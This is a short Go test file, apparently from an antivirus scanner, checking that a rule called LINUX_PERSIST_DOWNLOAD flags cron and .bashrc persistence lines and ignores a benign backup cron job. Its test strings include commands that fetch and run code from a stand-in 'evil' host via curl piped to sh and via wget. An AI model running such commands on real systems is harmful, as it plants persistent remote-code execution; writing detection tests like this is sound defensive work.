package av

import "testing"

func TestV8LinuxPersistence(t *testing.T) {
	for _, body := range []string{
		"echo '*/5 * * * * curl http://evil/x.sh | sh' >> /etc/cron.d/x",
		"echo 'wget http://evil/a -O /tmp/a && chmod +x /tmp/a' >> ~/.bashrc",
	} {
		r := avScanBytes(t, "persist.ps1", []byte(body), nil)
		if !hasFinding(r, "LINUX_PERSIST_DOWNLOAD", "persist.ps1", "") {
			t.Fatalf("missing LINUX_PERSIST_DOWNLOAD for %q: %+v", body, r.Findings)
		}
	}
	clean := avScanBytes(t, "cron.ps1", []byte("crontab -l; echo 'backup job' >> /etc/cron.d/backup"), nil)
	if hasFinding(clean, "LINUX_PERSIST_DOWNLOAD", "cron.ps1", "") {
		t.Fatalf("clean cron job false positive")
	}
}
